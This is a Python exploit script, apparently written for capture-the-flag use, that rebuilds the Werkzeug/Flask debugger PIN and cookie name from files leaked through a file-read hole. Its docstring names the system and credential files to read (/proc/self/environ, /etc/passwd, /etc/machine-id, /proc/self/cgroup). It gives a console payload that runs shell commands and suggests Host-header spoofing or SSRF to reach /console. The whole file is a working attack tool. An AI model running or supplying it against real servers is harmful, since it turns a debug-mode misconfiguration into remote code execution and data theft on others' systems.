#!/usr/bin/env python3
"""Werkzeug / Flask debugger PIN from leaked files (needs an LFI or file read).

Read these on the target, then fill in the values:

    username      who runs the app:  /proc/self/environ (USER=, HOME=), /etc/passwd, or guess (root, www-data, app)
    modname       'flask.app' (default)
    appname       'Flask' (default; 'wsgi_app' / 'DebuggedApplication' in rare setups)
    app_path      path of flask/app.py - shown in any traceback, e.g. /usr/local/lib/python3.11/site-packages/flask/app.py
    mac           /sys/class/net/eth0/address   (also try ens33, enp0s3... list: /proc/net/arp, /sys/class/net/)
    machine_id    /etc/machine-id if it exists, ELSE /proc/sys/kernel/random/boot_id
    cgroup        first line of /proc/self/cgroup. Werkzeug 3.1.x (verified on 3.1.9) appends the WHOLE line;
                  older releases append only the part after the last '/'. The script prints both.

    python3 werkzeug_pin.py                 # self-test against the installed werkzeug
    python3 werkzeug_pin.py root /usr/local/lib/python3.11/site-packages/flask/app.py 02:42:ac:11:00:02 <machine-id> '<cgroup line>'

Then open /console, enter the PIN, run:  __import__('os').popen('cat /flag*').read()
Notes: sha1 since Werkzeug 2.0 (md5 before - pass --md5). Werkzeug 3.1.x only serves the debugger to
trusted hosts ([".localhost", "127.0.0.1"]), so you may need Host: 127.0.0.1 or an SSRF to reach /console.
"""
import hashlib
import sys
from itertools import chain


def machine_id_value(machine_id, cgroup_line="", mode="full"):
    """mode 'full' = whole first cgroup line (Werkzeug 3.1.x), 'last' = part after the last '/' (older)."""
    cg = cgroup_line.strip()
    return machine_id.strip() + (cg if mode == "full" else cg.rpartition("/")[2])


def pin(username, app_path, mac, machine_id, cgroup_line="", modname="flask.app", appname="Flask", algo="sha1",
        mode="full"):
    node = str(int(mac.replace(":", "").replace("-", ""), 16)) if not str(mac).isdigit() else str(mac)
    public = [username, modname, appname, app_path]
    private = [node, machine_id_value(machine_id, cgroup_line, mode)]
    h = hashlib.new(algo)
    for bit in chain(public, private):
        if not bit:
            continue
        h.update(bit.encode() if isinstance(bit, str) else bit)
    h.update(b"cookiesalt")
    cookie_name = f"__wzd{h.hexdigest()[:20]}"
    h.update(b"pinsalt")
    num = f"{int(h.hexdigest(), 16):09d}"[:9]
    return "-".join(num[i:i + 3] for i in range(0, 9, 3)), cookie_name


def _selftest():
    import getpass
    import uuid

    import flask
    from werkzeug.debug import get_machine_id, get_pin_and_cookie_name
    app = flask.Flask(__name__)
    real_pin, real_cookie = get_pin_and_cookie_name(app)
    mid = get_machine_id()
    mid = mid.decode() if isinstance(mid, bytes) else mid
    mine = pin(getpass.getuser(), flask.app.__file__, str(uuid.getnode()), mid)
    assert mine == (real_pin, real_cookie), (mine, real_pin, real_cookie)
    # and the file-based path: rebuild machine id from the same files werkzeug reads
    raw = ""
    for fn in ("/etc/machine-id", "/proc/sys/kernel/random/boot_id"):
        try:
            raw = open(fn).readline().strip()
        except OSError:
            continue
        if raw:
            break
    try:
        cg = open("/proc/self/cgroup").readline()
    except OSError:
        cg = ""
    import importlib.metadata
    mode = next((m for m in ("full", "last") if machine_id_value(raw, cg, m) == mid), None)
    assert mode, (raw, cg, mid)
    assert pin(getpass.getuser(), flask.app.__file__, str(uuid.getnode()), raw, cg, mode=mode) == (real_pin, real_cookie)
    print(f"self-test OK: PIN and cookie match werkzeug {importlib.metadata.version('werkzeug')} "
          f"when rebuilt from /etc/machine-id + /proc/self/cgroup (cgroup mode: {mode})")


if __name__ == "__main__":
    args = [a for a in sys.argv[1:] if a != "--md5"]
    algo = "md5" if "--md5" in sys.argv else "sha1"
    if len(args) < 4:
        _selftest()
        sys.exit(0)
    user, path, mac, mid = args[:4]
    cg = args[4] if len(args) > 4 else ""
    for u in dict.fromkeys([user, "root", "www-data", "app", "ctf", "user"]):
        for mode in ("full", "last"):
            p, c = pin(u, path, mac, mid, cg, algo=algo, mode=mode)
            print(f"{u:10s} cgroup={mode:4s} PIN {p}   cookie {c}")
            if not cg:
                break
